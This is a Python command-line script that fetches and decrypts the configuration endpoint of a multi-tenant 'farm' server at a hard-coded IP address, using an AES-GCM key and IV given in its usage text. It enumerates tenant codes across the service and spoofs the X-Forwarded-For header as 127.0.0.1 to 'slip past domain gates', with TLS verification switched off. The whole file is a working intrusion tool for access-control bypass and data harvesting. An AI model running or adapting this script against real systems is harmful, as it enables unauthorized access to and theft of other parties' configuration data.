#!/usr/bin/env python3
"""Decrypt a multi-tenant farm's center config endpoint.

Usage:
  python3 decrypt_center.py --center https://154.38.99.115:8088 --code xx4 \
      --key 94389aeb39036c75d014d4f9fb940277 --iv 825ae5d814da

Notes:
  - Response shape: {"status":true,"data":{"data":"<base64url>"}}
  - base64url alphabet (-_) is mapped to base64 (+/) and padded to a multiple of 4.
  - AES-GCM/NoPadding, 16-byte tag appended to ciphertext (cryptography's AESGCM handles it).
  - Enumerate --code across tenant codes (xx1..xxN); missing tenants answer with a
    non-true status instead of ciphertext.
"""
import argparse
import base64
import json
import sys

import requests

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:  # pragma: no cover
    print("need: pip install cryptography", file=sys.stderr)
    raise SystemExit(2)


def b64url_to_bytes(s: str) -> bytes:
    s = s.replace("-", "+").replace("_", "/")
    pad = len(s) % 4
    if pad:
        s += "=" * (4 - pad)
    return base64.b64decode(s)


def run(center: str, code: str, key: str, iv: str, xff: str | None, timeout: int) -> int:
    url = f"{center.rstrip('/')}/index/index?code={code}"
    headers = {"User-Agent": "Mozilla/5.0"}
    if xff:
        headers["X-Forwarded-For"] = xff
    r = requests.get(url, headers=headers, timeout=timeout, verify=False)
    print(f"# {url} -> {r.status_code} {len(r.content)}B", file=sys.stderr)
    try:
        j = r.json()
    except Exception:
        print(r.text[:400], file=sys.stderr)
        return 1
    if not j.get("status"):
        print(json.dumps(j, ensure_ascii=False))
        return 0
    payload = (j.get("data") or {}).get("data")
    if not payload:
        print(json.dumps(j, ensure_ascii=False)[:400])
        return 1
    plain = AESGCM(key.encode()).decrypt(iv.encode(), b64url_to_bytes(payload), None)
    obj = json.loads(plain)
    print(json.dumps(obj, ensure_ascii=False, indent=2))
    return 0


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--center", required=True)
    ap.add_argument("--code", required=True)
    ap.add_argument("--key", required=True)
    ap.add_argument("--iv", required=True)
    ap.add_argument("--xff", default="127.0.0.1", help="X-Forwarded-For to slip past domain gates; empty to omit")
    ap.add_argument("--timeout", type=int, default=15)
    a = ap.parse_args()
    requests.packages.urllib3.disable_warnings()
    return run(a.center, a.code, a.key, a.iv, a.xff or None, a.timeout)


if __name__ == "__main__":
    raise SystemExit(main())
